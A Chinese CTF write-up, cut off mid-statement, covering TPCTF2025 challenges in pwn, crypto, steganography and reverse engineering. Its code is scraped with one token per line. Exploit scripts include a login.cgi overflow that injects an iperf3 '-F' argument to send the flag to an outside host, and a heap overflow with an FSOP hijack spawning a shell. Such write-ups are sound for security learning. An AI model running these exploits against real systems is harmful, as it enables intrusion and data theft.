<!-- 来源：https://blog.xmcve.com/2025/03/11/TPCTF2025-Writeup/ ｜ 抓取：2026-10-13 17:50 ｜ 发布：2025-03-11 -->
# TPCTF2025 Writeup

> 赛事：2025TPCTF ｜ 方向：collections ｜ 原文：https://blog.xmcve.com/2025/03/11/TPCTF2025-Writeup/
> 发布日期：2025-03-11 ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

本次 TPCTF2025，我们XMCVE-Polaris战队排名第14。

| 排名 |

| 队伍 |

| 总分 |

| 11 |

| N1STAR |

| 6265.6 |

| 12 |

| 天枢Dubhe |

| 6152.02 |

| 13 |

| Scr1w |

| 5838 |

| 14 |

| XMCVE-Polaris |

| 5422 |

| 15 |

| Arr3stY0u |

| 5126.8 |

| 16 |

| AAA |

| 5045.62 |

| 17 |

| Xp0int |

| 4920.48 |

| 18 |

| IronW0lf |

| 4866.32 |

| 19 |

| Vidar-Team |

| 4866 |

| 20 |

| 0psu3 |

| 4741 |

## PWN

### where is my rop

login.cgi : sub_1820 函数对我们的输入进行base64解析，将解析后的内容放入 byte_4100 中，允许输入的最大长度是 1024 ，因此刚好可以溢出到后面的 byte_4300 。

basement : sub_3ED0 函数执行了 iperf3 -c %s -p %s ，其中两个 %s 为用户可控制，因此可以使用 iperf3 的 -F 参数将 flag 带出。

```python
#!/usr/bin/env python3

# -*- coding:utf-8 -*-

from
 pwn 
import
 
*

context
.
clear
(
arch
=
'amd64'
,
 os
=
'linux'
,
 log_level
=
'debug'
)

base64_payload 
=
 base64
.
b64encode
(
(
b'110.42.237.28:60105 -F /*9*::\0'
)
.
ljust
(
512
,
 
b'\0'
)
 
+
 p8
(
9
)
)

payload 
=
 
f'''
POST /cgi-bin/login.cgi?login HTTP/1.1
Host: 127.0.0.1
User-Agent: Python3
Accept: */*
Authorization: Basic 
{
base64_payload
.
decode
(
)
}

Content-Length: 27

id=111111111111111111111111
'''
.
strip
(
)
.
replace
(
'\n'
,
 
'\r\n'
)

sh 
=
 remote
(
'61.147.171.106'
,
 
50226
)

sh
.
send
(
payload
.
encode
(
)
)

sh
.
interactive
(
)
```

### EZDB

函数主要有五个功能点，add_page、dele_page、add_record、dele_record、edit_record.

其中add_page申请了一个0x20大小的Page管理结构体，和一个0x400的堆块作为page，Page管理结构体如下。

add_record会从page中得到一块内存作为record，重点操作如下：

前面有对record_size的判断：

这里的逻辑是record_size+4要小于等于page_remain_size+1，这里很明显存在单字节溢出。

我们可以申请0x400-3大小的record，它是符合这里判断的，之后我们会得到offset=3，size=0x400-3的record，同时record的记录为4字节在offset=0处。

我们edit_record就可以修改上面的HIBYTE(v4)存储的值即size的高位，第二次edit的时候就可以溢出淹没后面的堆块。

因为有个Page管理结构体在堆上，所以利用起来很简单，我们构造如下：

就可以通过page泄露下一个Page Manager上的堆指针，同时我们再edit修改其中的page指针。

调用dele_page释放page指针，实现任意地址free。

gdb调试可以看到堆上是有个大堆块的，我们free他就能得到unsorted bin。

之后利用栈残留泄露libc基地址，二次构造溢出修改page、begin、end指针实现任意地址写，修改stdout结构体打apple即可。

EXP

```python
from
 pwn 
import
 
*

def
 
add_page
(
idx
)
:

 p
.
sendlineafter
(
'>>> '
,
 
str
(
1
)
)

 p
.
sendlineafter
(
'x: '
,
 
str
(
idx
)
)

def
 
dele_page
(
idx
)
:

 p
.
sendlineafter
(
'>>> '
,
 
str
(
2
)
)

 p
.
sendlineafter
(
'x: '
,
 
str
(
idx
)
)

def
 
add_record
(
idx
,
 size
,
 content
)
:

 p
.
sendlineafter
(
'>>> '
,
 
str
(
3
)
)

 p
.
sendlineafter
(
'x: '
,
 
str
(
idx
)
)

 p
.
sendlineafter
(
'th: '
,
 
str
(
size
)
)

 p
.
sendafter
(
'ar: '
,
 content
)

def
 
show_record
(
idx
,
 sid
)
:

 p
.
sendlineafter
(
'>>> '
,
 
str
(
4
)
)

 p
.
sendlineafter
(
'x: '
,
 
str
(
idx
)
)

 p
.
sendlineafter
(
'ID: '
,
 
str
(
sid
)
)

def
 
edit_record
(
idx
,
 sid
,
 size
,
 content
)
:

 p
.
sendlineafter
(
'>>> '
,
 
str
(
5
)
)

 p
.
sendlineafter
(
'x: '
,
 
str
(
idx
)
)

 p
.
sendlineafter
(
'ID: '
,
 
str
(
sid
)
)

 p
.
sendlineafter
(
'th: '
,
 
str
(
size
)
)

 p
.
sendafter
(
'ar: '
,
 content
)

p 
=
 remote
(
'223.112.5.141'
,
 
62497
)

elf 
=
 ELF
(
'./db'
)

libc 
=
 ELF
(
'./libc.so.6'
)

add_page
(
0
)

add_page
(
1
)

add_record
(
0
,
 
0x400
-
3
,
 p8
(
0x05
)
+
b'a'
*
0x100
)

add_record
(
1
,
 
0x10
,
 
b'a'
*
0x10
)

show_record
(
0
,
 
0
)

p
.
recvuntil
(
'ar: '
)

p
.
recv
(
0x410
-
3
)

heap_base 
=
 u64
(
p
.
recv
(
8
)
)
-
0x12320

print
(
'heap_base: '
,
hex
(
heap_base
)
)

payload 
=
 
b'\x05'
+
b'\x00'
*
(
0x408
-
4
)
+
p64
(
0x31
)
+
p64
(
heap_base
+
0x2a0
)

edit_record
(
0
,
 
0
,
 
len
(
payload
)
,
 payload
)

dele_page
(
1
)

add_page
(
1
)

add_page
(
2
)

add_record
(
2
,
 
0x3f0
,
 
b'a'
*
8
)

show_record
(
2
,
 
0
)

p
.
recvuntil
(
'ar: '
)

p
.
recv
(
8
)

libc
.
address 
=
 u64
(
p
.
recv
(
8
)
)
-
0x21b460

print
(
'libc:'
,
hex
(
libc
.
address
)
)

stdout 
=
 libc
.
address
+
0x21b780

wfile_jump 
=
 libc
.
address
+
0x2170c0

fake_io 
=
 flat
(
{

 
0x0
:
b' sh'
,

 
0xa0
:
p64
(
stdout
)
,

 
0x10
:
p64
(
libc
.
symbols
[
'system'
]
)
,

 
0x20
:
p64
(
stdout
)
,

 
0xd8
:
 p64
(
wfile_jump 
+
 
0x48
 
-
 
0x38
)
,

 
0x88
:
p64
(
stdout
-
0x30
)
,

 
0xe0
:
p64
(
stdout
-
8
)
,

}
,
filler
=
b'\x00'
)

payload 
=
 
b'\x05'
+
b'\x00'
*
(
0x408
-
4
)
+
p64
(
0x31
)
+
p64
(
stdout
-
0x10
)
+
p64
(
stdout
-
0x10
)
+
p64
(
stdout
+
0xe8
)
+
p64
(
stdout
-
0x10
)

edit_record
(
0
,
 
0
,
 
len
(
payload
)
,
 payload
)

add_record
(
1
,
 
0xf0
-
4
,
 
b'a'
*
4
+
fake_io
)

p
.
interactive
(
)
```

## CRYPTO

### randomized random

print(random.getrandbits(32)+flag[random.getrandbits(32)%len(flag)])

可以看作一次交互给出两个getrandbits(32)中前者的高24bit（实际测试会发现，加上flag的某一个值之后，会影响到低20bit，所以后面取了12bit，这就导致需要的数据更多，矩阵规模变大）

这其实就是不连续的MT19937考点，需要造矩阵。参考： huangx607087/Explore-MT19937

在得到state之后，意味着下式的a,b我们都知道了

爆破length，在数据足够多的情况下可以恢复flag

恢复state

恢复state

```python
from
 pwn 
import
 
*

from
 sage
.
all
 
import
 
*

from
 tqdm 
import
 
*

import
 random

unknow_bit 
=
 
20

sh 
=
 remote
(
'1.95.57.127'
,
 
3001
)

with
 
open
(
'./real_data.txt'
,
 
'w'
)
 
as
 f
:

 
# for i in trange(19968 // (32 - unknow_bit)):

 
for
 i 
in
 trange
(
2500
)
:

 f
.
write
(
sh
.
recvline
(
)
.
decode
(
)
)

 sh
.
sendline
(
b'xmcve'
)

print
(
'数据获取完毕'
)

RNG 
=
 random
.
Random
(
)

Dall 
=
 
list
(
map
(
int
,
 
open
(
'real_data.txt'
,
 
'r'
)
.
readlines
(
)
)
)

Dall 
=
 
[
(
i 
>>
 unknow_bit
)
 
<<
 unknow_bit 
for
 i 
in
 Dall
]

length 
=
 
len
(
Dall
)

print
(
length
)

def
 
construct_a_row
(
RNG
)
:

 row 
=
 
[
]

 
for
 i 
in
 
range
(
length
)
:

 a 
=
 RNG
.
getrandbits
(
32
)

 b 
=
 RNG
.
getrandbits
(
32
)

 row 
+=
 
list
(
map
(
int
,
 
bin
(
a 
>>
 unknow_bit 
<<
 unknow_bit
)
[
2
:
]
.
zfill
(
32
)
)
)

 
return
 row

print
(
"开始构造T矩阵"
)

T 
=
 
[
]

for
 i 
in
 trange
(
19968
)
:

 state 
=
 
[
0
]
 
*
 
624

 temp 
=
 
"0"
 
*
 i 
+
 
"1"
 
*
 
1
 
+
 
"0"
 
*
 
(
19968
 
-
 
1
 
-
 i
)

 
for
 j 
in
 
range
(
624
)
:

 state
[
j
]
 
=
 
int
(
temp
[
32
 
*
 j
:
32
 
*
 j 
+
 
32
]
,
 
2
)

 RNG
.
setstate
(
(
3
,
 
tuple
(
state 
+
 
[
624
]
)
,
 
None
)
)

 T
.
append
(
construct_a_row
(
RNG
)
)

T 
=
 Matrix
(
GF
(
2
)
,
 T
)

print
(
T
.
rank
(
)
)

print
(
"T矩阵构造完毕"
)

y 
=
 
[
]

print
(
"开始构造y向量"
)

for
 i 
in
 trange
(
length
)
:

 y 
+=
 
list
(
map
(
int
,
 
bin
(
Dall
[
i
]
)
[
2
:
]
.
zfill
(
32
)
)
)

y 
=
 vector
(
GF
(
2
)
,
 y
)

print
(
"y向量构造完毕"
)

s 
=
 T
.
solve_left
(
y
)

print
(
"求解完毕"
)

G 
=
 
[
]

for
 i 
in
 
range
(
624
)
:

 C 
=
 
0

 
for
 j 
in
 
range
(
32
)
:

 C 
<<
=
 
1

 C 
|
=
 
int
(
s
[
32
 
*
 i 
+
 j
]
)

 G
.
append
(
C
)

RNG1 
=
 random
.
Random
(
)

for
 i 
in
 
range
(
624
)
:

 G
[
i
]
 
=
 
int
(
G
[
i
]
)

RNG1
.
setstate
(
(
int
(
3
)
,
 
tuple
(
G 
+
 
[
int
(
624
)
]
)
,
 
None
)
)

print
(
'state: '
,
 
(
int
(
3
)
,
 
tuple
(
G 
+
 
[
int
(
624
)
]
)
,
 
None
)
)

temp 
=
 
[
]

for
 i 
in
 
range
(
20
)
:

 a 
=
 RNG1
.
getrandbits
(
32
)

 b 
=
 RNG1
.
getrandbits
(
32
)

 temp
.
append
(
a 
>>
 unknow_bit 
<<
 unknow_bit
)

print
(
temp
)

print
(
Dall
[
:
20
]
)
```

如果T矩阵的秩不够大的情况下，恢复的state是不正确的。数据量一大就导致内存不够用。

求flag

求flag

```python
import
 random

import
 string

table 
=
 string
.
printable
[
:
-
6
]

RNG 
=
 random
.
Random
(
)

Dall 
=
 
list
(
map
(
int
,
 
open
(
'real_data.txt'
,
 
'r'
)
.
readlines
(
)
)
)

state 
=
 
(
3
,
 
(
2147483648
,
 
2938351286
,
 
983961062
,
 
1377414612
,
 
2340578464
,
 
2029094667
,
 
1756003747
,
 
3603977491
,
 
2298953755
,
 
1774755199
,
 
1940120296
,
 
664966565
,
 
680139509
,
 
3175303219
,
 
1272245255
,
 
2334681800
,
 
4080679718
,
 
4112169696
,
 
2047083706
,
 
4229572283
,
 
3474166640
,
 
992203239
,
 
4177788370
,
 
677192150
,
 
1801694814
,
 
1050947546
,
 
2754102008
,
 
2335707469
,
 
1446881541
,
 
2207621956
,
 
175137268
,
 
4149751610
,
 
4138056279
,
 
3313024360
,
 
133148655
,
 
97359402
,
 
725951987
,
 
2415034365
,
 
4143651374
,
 
758020228
,
 
3486101728
,
 
1763010333
,
 
3705559464
,
 
1212580247
,
 
301411470
,
 
873062078
,
 
2488959278
,
 
1689177684
,
 
1513374848
,
 
233721491
,
 
1920403367
,
 
1818889418
,
 
4242657088
,
 
3608765588
,
 
1357009912
,
 
1613444912
,
 
2511162952
,
 
412572684
,
 
307184275
,
 
68731362
,
 
785311899
,
 
504004798
,
 
4160078560
,
 
2000494845
,
 
2783899303
,
 
2251652250
,
 
2539687987
,
 
498349046
,
 
3761736798
,
 
653908615
,
 
2441568119
,
 
1963112756
,
 
1169460280
,
 
4238002019
,
 
2492820822
,
 
2379165321
,
 
236913030
,
 
941771073
,
 
3118582859
,
 
4177241872
,
 
3385775396
,
 
866615466
,
 
3034260342
,
 
3931734163
,
 
2578100747
,
 
3142582605
,
 
1806859365
,
 
1605503563
,
 
662094221
,
 
1141986658
,
 
1892968001
,
 
1592378653
,
 
4199941182
,
 
4021546935
,
 
1983669830
,
 
1746760570
,
 
943118369
,
 
1535288703
,
 
2172803919
,
 
3072682653
,
 
3490749922
,
 
143567687
,
 
2495441905
,
 
3872720887
,
 
3241199084
,
 
1567976697
,
 
1608608986
,
 
710504190
,
 
1327210388
,
 
452362779
,
 
1615818367
,
 
3223824369
,
 
2854414851
,
 
3359768871
,
 
235034647
,
 
3858179505
,
 
3227030063
,
 
1598198767
,
 
1194321185
,
 
271471413
,
 
2107887394
,
 
2559166768
,
 
1002096011
,
 
2197138314
,
 
3897785599
,
 
3105023530
,
 
1121408527
,
 
404697844
,
 
2681074030
,
 
1620419924
,
 
3916367611
,
 
2521321279
,
 
612611838
,
 
1026232399
,
 
1106261903
,
 
1857283107
,
 
536971160
,
 
3842950698
,
 
319512488
,
 
3156467537
,
 
4215448564
,
 
3243925496
,
 
3930672048
,
 
2516946812
,
 
106265645
,
 
4038727366
,
 
3156817598
,
 
3676721337
,
 
3487534880
,
 
4002955607
,
 
1987441968
,
 
3960833111
,
 
2932082444
,
 
1498151705
,
 
3464508133
,
 
1981340560
,
 
3748080806
,
 
148708229
,
 
2262167057
,
 
1855883381
,
 
1869268258
,
 
1858155537
,
 
17550392
,
 
4059639439
,
 
4206328451
,
 
1503247839
,
 
4091457140
,
 
3046000298
,
 
2996223407
,
 
844503663
,
 
3096951106
,
 
3563117461
,
 
202483231
,
 
2306463055
,
 
1305420337
,
 
2385877863
,
 
864655931
,
 
3489432835
,
 
988422242
,
 
2650823644
,
 
3812531245
,
 
3859102209
,
 
1546408730
,
 
1319146799
,
 
2317943091
,
 
1576224288
,
 
1138761335
,
 
3054145490
,
 
3762433562
,
 
1001672492
,
 
2218885548
,
 
4026649779
,
 
1053326181
,
 
121206065
,
 
1890833318
,
 
915942531
,
 
3714456446
,
 
3130921259
,
 
951802615
,
 
1070415781
,
 
3614377234
,
 
1147885984
,
 
4278915957
,
 
134774000
,
 
412221005
,
 
895932225
,
 
3294991187
,
 
541615016
,
 
1236024342
,
 
2571798701
,
 
541483137
,
 
1129698684
,
 
1265412763
,
 
2418753069
,
 
2709263061
,
 
585855008
,
 
3574058805
,
 
637968802
,
 
2837473688
,
 
1220889023
,
 
448293436
,
 
1044670811
,
 
786232579
,
 
846443904
,
 
3144362712
,
 
1012384520
,
 
2209491099
,
 
1047343191
,
 
2886615799
,
 
2596471556
,
 
122279812
,
 
2667462834
,
 
1997682659
,
 
3898177482
,
 
67694141
,
 
23320135
,
 
1755947460
,
 
598415033
,
 
2654929322
,
 
57957890
,
 
2454922100
,
 
3507404789
,
 
1846167663
,
 
1420567386
,
 
2148914740
,
 
1645039752
,
 
3048031422
,
 
567816399
,
 
783741421
,
 
999326063
,
 
3086260039
,
 
2158110500
,
 
4258084946
,
 
2836689928
,
 
2276640230
,
 
2920104452
,
 
874275418
,
 
3388188583
,
 
4250312994
,
 
2611736976
,
 
2408763388
,
 
3400914965
,
 
1574944129
,
 
4106324462
,
 
2844718166
,
 
457076585
,
 
1980501265
,
 
3925053602
,
 
739850189
,
 
4285364158
,
 
2886133023
,
 
2414827566
,
 
342138241
,
 
2309767159
,
 
53900460
,
 
2542780491
,
 
121336283
,
 
3766893491
,
 
769130332
,
 
4105715542
,
 
593320502
,
 
3988727155
,
 
1525583257
,
 
2431824911
,
 
685791786
,
 
4201549413
,
 
1956612686
,
 
3126554872
,
 
3869608906
,
 
1731909863
,
 
4187490113
,
 
577896113
,
 
4069250007
,
 
1474270346
,
 
271439259
,
 
629147395
,
 
600335368
,
 
3850868746
,
 
2414669308
,
 
2383509550
,
 
64466199
,
 
814308261
,
 
3594807932
,
 
1435498205
,
 
802684846
,
 
2282024825
,
 
3480793168
,
 
2063257251
,
 
2860383623
,
 
2210942360
,
 
1669867493
,
 
853877397
,
 
924873177
,
 
2424810117
,
 
2909846482
,
 
3615916019
,
 
832334717
,
 
3405279654
,
 
1969043638
,
 
2549592943
,
 
3943809965
,
 
1480786658
,
 
3341948592
,
 
1996326007
,
 
128593545
,
 
4109231770
,
 
2387919651
,
 
654993640
,
 
253145649
,
 
2956249345
,
 
1226516591
,
 
952923799
,
 
1356283620
,
 
4161211148
,
 
1254787881
,
 
4209440111
,
 
151156432
,
 
4111302931
,
 
1998290868
,
 
1226592237
,
 
1907508368
,
 
3416658890
,
 
251833537
,
 
3518024278
,
 
2124405149
,
 
2420790799
,
 
531952425
,
 
2933697279
,
 
580257479
,
 
763538451
,
 
704680592
,
 
3707273586
,
 
1240034059
,
 
3078540258
,
 
19935341
,
 
3655817217
,
 
628170136
,
 
2945669005
,
 
4175341147
,
 
2882466436
,
 
174692274
,
 
3223641125
,
 
686603734
,
 
942174165
,
 
490863961
,
 
456771670
,
 
3857548297
,
 
2956957837
,
 
380925679
,
 
1511625344
,
 
1444175885
,
 
2408753985
,
 
1396628453
,
 
2621857825
,
 
978064337
,
 
3299329616
,
 
1663004740
,
 
742967711
,
 
2704140187
,
 
2144373929
,
 
1196205771
,
 
570556470
,
 
1481508645
,
 
3128135676
,
 
394417282
,
 
308182369
,
 
360454193
,
 
4046908531
,
 
1967349139
,
 
3122308380
,
 
2185351432
,
 
747717907
,
 
3424524152
,
 
437529098
,
 
4044070038
,
 
2694712614
,
 
3154615320
,
 
1340615266
,
 
603129791
,
 
2268462640
,
 
3290996515
,
 
1401083500
,
 
1830213512
,
 
1347873991
,
 
2631712424
,
 
808187092
,
 
3382759744
,
 
2218468839
,
 
3733940743
,
 
4100778868
,
 
2812633850
,
 
3566122785
,
 
2072621099
,
 
3496671216
,
 
3441539245
,
 
107169851
,
 
1857300714
,
 
1148459143
,
 
3967146459
,
 
3696100475
,
 
1820081478
,
 
3988199380
,
 
412556378
,
 
901569663
,
 
4163069092
,
 
3229816740
,
 
3574118042
,
 
3986229728
,
 
311643534
,
 
902425575
,
 
663832871
,
 
1904752408
,
 
1338929844
,
 
2114136687
,
 
3270527331
,
 
718482387
,
 
317992066
,
 
2533986459
,
 
4050753854
,
 
551001831
,
 
2806191130
,
 
2125051077
,
 
673958059
,
 
3778141530
,
 
1232808332
,
 
3807666979
,
 
832433391
,
 
906864965
,
 
3554603973
,
 
2882081386
,
 
3991759250
,
 
2202058991
,
 
3226474967
,
 
3996354506
,
 
3332175345
,
 
3003974730
,
 
3444366290
,
 
3191493655
,
 
3325993269
,
 
1107923061
,
 
2039058722
,
 
2919046140
,
 
883866961
,
 
48421825
,
 
650878747
,
 
525835204
,
 
1088742243
,
 
3307992973
,
 
730183318
,
 
1025760506
,
 
3298999916
,
 
1921927537
,
 
1015803029
,
 
3312751987
,
 
4143493976
,
 
3850682509
,
 
1631083748
,
 
272830459
,
 
1109674131
,
 
1839430947
,
 
1968816208
,
 
879391174
,
 
1289303066
,
 
3818281165
,
 
4031756894
,
 
1700656843
,
 
4115051764
,
 
958573023
,
 
1483117762
,
 
2428566357
,
 
1579815121
,
 
787652912
,
 
549804702
,
 
2915663345
,
 
570719535
,
 
2758566063
,
 
2395472683
,
 
1837388467
,
 
2692565403
,
 
818529520
,
 
1164474089
,
 
2518762291
,
 
545735395
,
 
2583854693
,
 
1321850673
,
 
1276210126
,
 
140789820
,
 
756023887
,
 
3516321408
,
 
1039538263
,
 
2700447004
,
 
1119743273
,
 
3631713605
,
 
2665423697
,
 
3668740252
,
 
1699031217
,
 
962793530
,
 
2564977699
,
 
2230278585
,
 
2916273892
,
 
3152226294
,
 
3613592233
,
 
2298902512
,
 
3704850004
,
 
1793113637
,
 
195072103
,
 
2929310897
,
 
2652516913
,
 
2480356929
,
 
2299667300
,
 
1317241732
,
 
3327720511
,
 
2545277349
,
 
2481433538
,
 
1779675667
,
 
1522258654
,
 
1265821857
,
 
3549371168
,
 
1266405659
,
 
3158482938
,
 
3423919465
,
 
2067414334
,
 
1188032020
,
 
3983483806
,
 
131911524
,
 
1134110138
,
 
612172872
,
 
1968776034
,
 
861683379
,
 
3803678675
,
 
4238732903
,
 
1079514494
,
 
200452030
,
 
1284884589
,
 
2693415241
,
 
2707784640
,
 
3519955898
,
 
3110776523
,
 
1240495214
,
 
1486374376
,
 
2777214968
,
 
2284592337
,
 
3267989328
,
 
2862685591
,
 
681810543
,
 
2005142745
,
 
2763374176
,
 
1295501880
,
 
221385700
,
 
3907812524
,
 
477692539
,
 
3913491728
,
 
1619746686
,
 
1191196152
,
 
2120015792
,
 
3531133980
,
 
232146103
,
 
3145826123
,
 
3422488314
,
 
2222290057
,
 
2913440968
,
 
3807360829
,
 
3021911262
,
 
2107435786
,
 
807005194
,
 
1427383695
,
 
2624235418
,
 
2966732055
,
 
3078437067
,
 
4097129682
,
 
1309651635
,
 
2663416892
,
 
2769402502
,
 
1488464248
,
 
3315834957
,
 
1367480981
,
 
3739793022
,
 
2812804608
,
 
3946586271
,
 
1578011618
,
 
365000619
,
 
2315425544
,
 
4120327077
,
 
2279405238
,
 
3904731682
,
 
3310522568
,
 
785903685
,
 
1937602500
,
 
1330480940
,
 
478449660
,
 
3376516509
,
 
1977672860
,
 
2389914447
,
 
2339028017
,
 
2510470610
,
 
492087132
,
 
457869913
,
 
893281893
,
 
2928086441
,
 
2867436592
,
 
2433248535
,
 
2569395293
,
 
2388114729
,
 
110480196
,
 
624
)
,
 
None
)

RNG
.
setstate
(
state
)

flags 
=
 
[
]

index 
=
 
[
]

for
 i 
in
 
range
(
len
(
Dall
)
)
:

 a 
=
 RNG
.
getrandbits
(
32
)

 b 
=
 RNG
.
getrandbits
(
32
)

 tmp_flag 
=
 Dall
[
i
]
-
a
 
if
 
0
<
 tmp_flag
<
255
 
and
 
chr
(
tmp_flag
)
 
in
 table
:

 flags
.
append
(
tmp_flag
)

 index
.
append
(
b
)

for
 flag_len 
in
 
range
(
len
(
set
(
flags
)
)
,
 
100
)
:

 tmp_index 
=
 
[
i
%
flag_len 
for
 i 
in
 index
]

 tmp_flag 
=
 
[
]

 
for
 i 
in
 
range
(
flag_len
)
:

 
if
 i 
in
 tmp_index
:

 tt 
=
 tmp_index
.
index
(
i
)

 tmp_flag
.
append
(
flags
[
tt
]
)

 
else
:

 tmp_flag
.
append
(
ord
(
'?'
)
)

 tmp_flag 
=
 
bytes
(
tmp_flag
)

 
if
 tmp_flag
.
startswith
(
b'TPCTF{'
)
:

 
print
(
tmp_flag
)
 
# TPCTF{Ez_MTI9937_pr3d1cTi0n}
```

### nanonymous msg

直接复制题面信息，放到CyberChef中To Hex可以看到隐藏的信息

参考链接：

https://www.utf8-chartable.de/unicode-utf8-table.pl?start=917760

在上面参考链接中找到了类似的四字节十六进制值，猜测与本题有关系

用以下代码将四字节的十六进制值转为 VARIATION SELECTOR- 后的十进制值

```python
# hex_data = "f3a08480"

hex_data 
=
 
"f3a08796f3a08696f3a0849ff3a08796f3a08597f3a086abf3a085aff3a086a7f3a085aef3a084aef3a087a6f3a0879bf3a084a3f3a086a4f3a084a7f3a0879bf3a084aaf3a085a3f3a087acf3a086a6f3a084aaf3a086a7f3a085aef3a0879bf3a084a7f3a086aaf3a0879bf3a085aff3a087aef3a085aef3a087acf3a087acf3a0879bf3a087a6f3a084a2f3a085aef3a0879bf3a085a7f3a085a2f3a084aef3a085aff3a0879bf3a087aff3a086a7f3a084aaf3a087a6f3a085aef3a087aef3a086a6f3a0879bf3a086a4f3a085a7f3a0879bf3a086a7f3a086a4f3a087aef3a087a6f3a085aef3a086a7f3a0879bf3a085a3f3a084aaf3a084aaf3a0879bf3a085a7f3a086a7f3a086a4f3a085aaf3a0879bf3a085a6f3a085aef3a085a7f3a084aff3a086a4f3a085a3f3a0879bf3a084aff3a087a6f3a085a7f3a0879bf3a086a5f3a086a4f3a086a5f3a086a5f3a0879bf3a086aef3a087aef3a084aef3a085a2f3a087acf3a087aa"

data 
=
 
bytes
.
fromhex
(
hex_data
)

res 
=
 data
.
decode
(
)

dic 
=
 
{
}

for
 item 
in
 res
:

 tmp 
=
 
ord
(
item
)
-
0xe0100
+
17

 
print
(
tmp
,
 end
=
" "
)

 
if
 tmp 
not
 
in
 dic
:

 dic
[
tmp
]
 
=
 
1

 
else
:

 dic
[
tmp
]
 
+=
 
1

print
(
dic
)
```

转换后可以得到如下内容

```none
231 167 48 231 104 188 128 184 127 63 247 236 52 181 56 236 59 116 253 183 59 184 127 236 56 187 236 128 255 127 253 253 236 247 51 127 236 120 115 63 128 236 256 184 59 247 127 255 183 236 181 120 236 184 181 255 247 127 184 236 116 59 59 236 120 184 181 123 236 119 127 120 64 181 116 236 64 247 120 236 182 181 182 182 236 191 255 63 115 253 251
```

除去flag格式对应的密文，映射成字母

```python
data 
=
 
'231 167 48 231 104 188 128 184 127 63 247 236 52 181 56 236 59 116 253 183 59 184 127 236 56 187 236 128 255 127 253 253 236 247 51 127 236 120 115 63 128 236 256 184 59 247 127 255 183 236 181 120 236 184 181 255 247 127 184 236 116 59 59 236 120 184 181 123 236 119 127 120 64 181 116 236 64 247 120 236 182 181 182 182 236 191 255 63 115 253 251'

data 
=
 
[
int
(
i
)
 
for
 i 
in
 data
.
split
(
' '
)
]
[
6
:
-
1
]

print
(
data
)

dict1 
=
 
{
}

cs 
=
 data

# 构建字典

for
 i 
in
 cs
:

 
if
 i 
not
 
in
 dict1
:

 dict1
[
i
]
 
=
 
chr
(
len
(
dict1
)
 
+
 
ord
(
'a'
)
)

print
(
dict1
)

# 映射

tmp 
=
 
''

for
 i 
in
 cs
:

 tmp 
+=
 dict1
[
i
]

print
(
tmp
.
replace
(
dict1
[
236
]
,
 
' '
)
)
 
# 下划线断句
```

单表替换，放到quipquip里，得到 great job inspire by guess the flag writeup of router nii from cefkon ktf dodd quals

前面明显有意义，但后面没解出来，检索发现题目原型

文章题目符合格式，故可确定为 great job inspire by guess the flag writeup of router nii from defcon ctf 2022 quals

通过密文格式（其实上叙文章里也提到了），能确认flag里的内容应该是小写，且flag里的 o 都该改成 0 ，提交后不对。

于是尝试其他CTF数字代换（leet）， s 换成 5 时得解

```python
data 
=
 
'231 167 48 231 104 188 128 184 127 63 247 236 52 181 56 236 59 116 253 183 59 184 127 236 56 187 236 128 255 127 253 253 236 247 51 127 236 120 115 63 128 236 256 184 59 247 127 255 183 236 181 120 236 184 181 255 247 127 184 236 116 59 59 236 120 184 181 123 236 119 127 120 64 181 116 236 64 247 120 236 182 181 182 182 236 191 255 63 115 253 251'

data 
=
 
[
int
(
i
)
 
for
 i 
in
 data
.
split
(
' '
)
]
[
6
:
-
1
]

dict1 
=
 
{
}

cs 
=
 data

# 构建字典

for
 i 
in
 cs
:

 
if
 i 
not
 
in
 dict1
:

 dict1
[
i
]
 
=
 
chr
(
len
(
dict1
)
 
+
 
ord
(
'a'
)
)

# 映射

tmp 
=
 
''

for
 i 
in
 cs
:

 tmp 
+=
 dict1
[
i
]

print
(
tmp
.
replace
(
dict1
[
236
]
,
 
' '
)
)
 
# 下划线断句

a 
=
 
"TPCTF{great_job_inspire_by_guess_the_flag_writeup_of_router_nii_from_defcon_ctf_2022_quals}"

a 
=
 a
.
replace
(
'o'
,
 
'0'
)

a 
=
 a
.
replace
(
's'
,
 
'5'
)

assert
 
len
(
set
(
[
i 
for
 i 
in
 a
]
)
)
 
==
 
30

print
(
a
)
 
# TPCTF{great_j0b_in5pire_by_gue55_the_flag_writeup_0f_r0uter_nii_fr0m_defc0n_ctf_2022_qual5}
```

## RE

### potable

一个MBR程序

使用binwalk -Me可以分离出一个X86 64的PE文件和ARM架构的ELF文件

写脚本提取出来

```python
f 
=
 
open
(
"portable_ef3c5f3a7155c5a4c6f0b08606dea575.exe"
,
"rb"
)
.
read
(
)

exe_data
=
 f
[
0x9C000
:
]

open
(
"dump"
,
"wb"
)
.
write
(
exe_data
)

print
(
"end!!!!!!!"
)

exe_data
=
 f
[
0x10000
:
]

open
(
"dump.exe"
,
"wb"
)
.
write
(
exe_data
)

print
(
"end!!!!!!!"
)
```

分析ELF文件 根据交叉引用发现关键

写脚本解密即可

```python
data 
=
[
 
0x34
,
 
0x2A
,
 
0x42
,
 
0x0E
,
 
0x00
,
 
0x1D
,
 
0x5C
,
 
0x33
,
 
0x5E
,
 
0x44
,
 
 
0x3E
,
 
0x1A
,
 
0x0B
,
 
0x5C
,
 
0x2C
,
 
0x3A
,
 
0x5F
,
 
0x22
,
 
0x03
,
 
0x28
,
 
 
0x36
,
 
0x1B
,
 
0x07
,
 
0x31
,
 
0x8D
,
 
0xDE
,
 
0x10
,
 
0xA2
,
 
0xEB
,
 
0xB2
,
 
 
0xDA
,
 
0xA2
,
 
0xD8
,
 
0x18
,
 
0x0D
,
 
0x17
,
 
0x1C
,
 
0x1F
,
 
0xBD
,
 
0xD9
,
 
 
0x1D
,
 
0xBF
,
 
0xEB
,
 
0xA2
,
 
0xD8
,
 
0x16
,
 
0x0D
,
 
0xA0
,
 
0xF6
,
 
0x30
,
 
 
0xBD
,
 
0xD8
,
 
0x17
,
 
0xBE
,
 
0xDA
,
 
0x0F
,
 
0xAB
,
 
0xC1
,
 
0xAE
,
 
0xEA
,
 
 
0x8D
,
 
0xDE
,
 
0x11
,
 
0x01
,
 
0xA1
,
 
0xC5

]

flag 
=
 
[
]

print
(
len
(
data
)
)

key 
=
 
b"Cosmopolitan"

for
 i 
in
 
range
(
66
)
:

 flag
.
append
(
data
[
i
]
^
key
[
i
%
12
]
)

flag 
=
 
b"TPCTF{"
+
bytes
(
flag
)
+
b"}"

# 要运行的程序路径

program_path 
=
 
